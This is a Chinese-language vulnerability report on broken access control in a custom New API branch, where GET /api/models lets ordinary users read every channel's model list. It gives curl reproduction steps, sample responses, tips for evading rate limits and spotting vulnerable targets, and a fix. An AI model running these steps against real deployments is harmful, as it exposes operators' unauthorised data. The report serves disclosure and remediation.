# New API 定制分支 GET /api/models 未挂 RootAuth（role=1 越权读取全量渠道模型清单）

## 1. 结论
`GET /api/models` 在管理员族路由中本应挂 `RootAuth`，该定制分支（`2026.11.12-model-health-reset`）的无斜杠版本被装配成 `UserAuth`：
任意 `role=1` 普通用户（dashboard JWT）即可拿到 **「渠道 ID → 该渠道模型列表」全量映射**，覆盖本账号所在分组不可见的上下游渠道模型。
带尾斜杠的 `/api/models/` 仍是 `RootAuth`（403），说明是**路由级鉴权装配缺陷**而非公开数据。

性质：broken access control / 越权信息泄露（渠道拓扑 + 未开放模型名）。
影响面：渠道数量、渠道 ID、每渠道支持的模型型号、上游供应商分布（PaLM-2 / claude-3-opus / ERNIE / ChatGLM / SparkDesk / hunyuan / sora-2 等）。
不涉及：`base_url`、上游 key、`sk-` 令牌、账号邮箱等敏感字段。

## 2. 前置条件
1. 目标是 New API 系：响应头 `X-New-Api-Version` 或 `GET /api/status` 的 `data.version`。
2. 任意一个有效 dashboard 会话，**role=1 即可**（自助注册 / 弱口令 / 已有账号）。
   - 只拿到 `sk-` 网关令牌不行，必须是 dashboard 的 access_token（JWT）。
3. 每个请求之间间隔 ≥2s，注意 `/api/user/*` 的 IP 级限流（429 + Retry-After）。
4. 本机若有 HTTP 代理，`curl` 必须加 `--noproxy '*'`，否则拿到的是出口代理页面。

## 3. 复现步骤

### 3.1 取会话
```http
POST /api/user/login HTTP/1.1
Host: <target>
Content-Type: application/json

{"username":"<账号>","password":"<口令>"}
```
预期：
```json
{"data":{"access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","user":{"id":1195,"role":1}},
 "success":true}
```
记下 `id`（下文用 `<UID>`）与 `access_token`（下文用 `<JWT>`）。
注意：access_token 有效期仅 900s，长流程要重新登录取新 token。

### 3.2 主验证（命中点）
```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code} SIZE:%{size_download}\n' \
  -H 'Authorization: Bearer <JWT>' \
  -H 'New-Api-User: <UID>' \
  'https://<target>/api/models'
```
命中回显（实测样例，节选）：
```
HTTP 200 SIZE:27208
{"data":{"1":["sora-2","sora-2-pro"],"11":["PaLM-2"],
 "14":["claude-3-sonnet-20240229","claude-3-opus-20240229", ...],
 ...,"63":[...]},"success":true}
```
判据：`data` 的 **key 是渠道 ID**、value 是模型名数组；渠道数、模型条目数远超本用户可见范围即为越权。
实测规模：44 个渠道键（ID 1,4,11,14…63，其中 20/37/59/60 为 `null`）、1174 条模型项。

### 3.3 对照 A：尾斜杠路由仍挂 RootAuth
```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code}\n' \
  -H 'Authorization: Bearer <JWT>' 'https://<target>/api/models/'
```
预期：
```
HTTP 403
{"code":"AUTH_INSUFFICIENT_PRIVILEGE","message":"Unauthorized, insufficient privileges","success":false}
```
含义：管理员版本端点确实存在且有权限闸门 → 无斜杠那条属**漏挂**，不是设计上公开。

### 3.4 对照 B：匿名不可读
```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code}\n' 'https://<target>/api/models'
```
预期：
```
HTTP 401
{"code":"AUTH_UNAUTHORIZED","message":"Unauthorized, invalid access token","success":false}
```
含义：接口需要令牌，排除「完全公开接口」的解释，问题被锁定在**权限层级**（UserAuth 顶替 RootAuth）。

### 3.5 对照 C：本用户可见视图量级差
```bash
curl -sS --noproxy '*' -H 'Authorization: Bearer <JWT>' -H 'New-Api-User: <UID>' \
  'https://<target>/api/user/models'
```
预期：HTTP 200，`data` 为字符串数组，通常只有几十条（实测 58 条 / 1218B）。
含义：`/api/models` 读的是**渠道表**而非用户视图，量级差即为越权证明。

### 3.6 参数无关性（可选，加固结论）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Authorization: Bearer <JWT>' 'https://<target>/api/models?status_only=true'
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Authorization: Bearer <JWT>' 'https://<target>/api/models?x=1'
```
均 200 且与主验证同长度 → 差异来自**尾斜杠路由**，与查询参数无关。

## 4. 同批管理员族对照（全部 403，进一步定位装配面）
以 role=1 会话请求，预期 `AUTH_INSUFFICIENT_PRIVILEGE`：
```
/api/channel/models
/api/channel/models_enabled
/api/channel/default_base_urls
/api/ratio_sync/channels
/api/prefill_group/
/api/vendors/
```
只有 `/api/models`（无斜杠）漏网 → 把修复点精确定位到该路由的中间件装配。

## 5. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `/api/models` 200 但 `data` 是字符串数组/只有自己的模型 | 该版本已修，或该分支的 `/api/models` 本来就指向用户视图 |
| `/api/models/` 也返回 200 | 整个端点族都没鉴权，属另一类问题（更低门槛，直接匿名试） |
| 401 `AUTH_UNAUTHORIZED` | token 无效/过期（900s），`New-Api-User` 与 JWT sub 不一致 |
| 403 但 `/api/models` 也 403 | 装配正常，放弃这条 |
| 返回 HTML / 代理错误页 / 502 | 漏了 `--noproxy '*'` 或出口被墙 |
| 429 | 触发 `/api/user/*` 限流，退避 60s 或换出口 |

## 6. 加固建议（供报告引用）
`GET /api/models` 的无斜杠路由改为与 `/api/models/` 一致的 `RootAuth`；或者把渠道级模型聚合拆到显式的管理员前缀下，避免同族端点出现「有斜杠/无斜杠」两套中间件。